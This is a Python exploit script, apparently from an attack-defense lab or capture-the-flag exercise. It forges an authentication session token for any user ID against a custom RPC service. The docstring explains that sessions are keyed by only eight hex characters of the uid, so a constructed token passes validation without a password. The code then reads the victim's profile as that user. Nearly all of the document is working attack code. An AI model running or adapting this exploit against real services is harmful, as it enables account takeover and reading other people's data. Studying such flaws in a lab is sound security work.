#!/usr/bin/env python3
"""v1 second stage (logic): forge an AUTH session token for any uid.

v1 issues self-describing tokens `<16 hex uid><20 random hex>` and keys
sessions in Redis by only 8 hex chars taken from the middle of the token
(`token[8:16]`, i.e. the uid's low 32 bits). An attacker who knows a target
uid can therefore construct the *same* Redis key and pass VALIDATE_SESSION
for that user -- no password, no memory corruption.

Usage: RADIO_HOST=<front-ip> RADIO_PORT=8080 python3 v1_auth_forge.py <victim_uid>
"""
import os, socket, struct, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    import front_inprocess as radio
except Exception:
    import radio

SID_AUTH, SID_SOCIAL = 1, 2
OP_VALIDATE = 4
OP_GET_PROFILE = 7


def _recvn(s, n, t=6):
    s.settimeout(t); b = b""
    while len(b) < n:
        c = s.recv(n - len(b))
        if not c:
            raise RuntimeError("closed")
        b += c
    return b


def _call(ip, port, secret, sid, op, payload):
    s = socket.create_connection((ip, port), timeout=5)
    s.sendall(radio.rpc_frame(secret, sid, op, payload, rid=1))
    hdr = _recvn(s, 56)
    plen = struct.unpack("<I", hdr[12:16])[0]
    body = _recvn(s, plen) if plen else b""
    s.close()
    return body


def forge(social_host, social_port, auth_host, auth_port, secret, victim_uid):
    tok = ("%016x" % victim_uid + "0" * 20).encode()
    v = _call(auth_host, auth_port, secret, SID_AUTH, OP_VALIDATE, struct.pack("36s", tok))
    assert v[0] == 0, "VALIDATE rejected forged token"
    assert struct.unpack("<Q", v[1:9])[0] == victim_uid
    # read the victim's profile as the victim
    gp = _call(social_host, social_port, secret, SID_SOCIAL, OP_GET_PROFILE,
               struct.pack("<QQ36s", victim_uid, victim_uid, tok))
    return gp[9:9 + 512].split(b"\x00")[0]


if __name__ == "__main__":
    import subprocess
    victim = int(sys.argv[1]) if len(sys.argv) > 1 else 1
    secret = radio.find_secret(1)
    def ip(name):
        o = subprocess.check_output(["docker", "inspect", "-f",
            "{{range .NetworkSettings.Networks}}{{.IPAddress}} {{end}}", name]).decode().split()
        return [x for x in o if x[:1].isdigit()][0]
    a = radio.find_auth(1); s = [n for n in subprocess.check_output(["docker","ps","--format","{{.Names}}"]).decode().split()
                                 if "-v1-social-1" in n][0]
    about = forge(ip(s), 9002, ip(a), 9001, secret, victim)
    print("forged token for uid", victim, "-> about:", about)
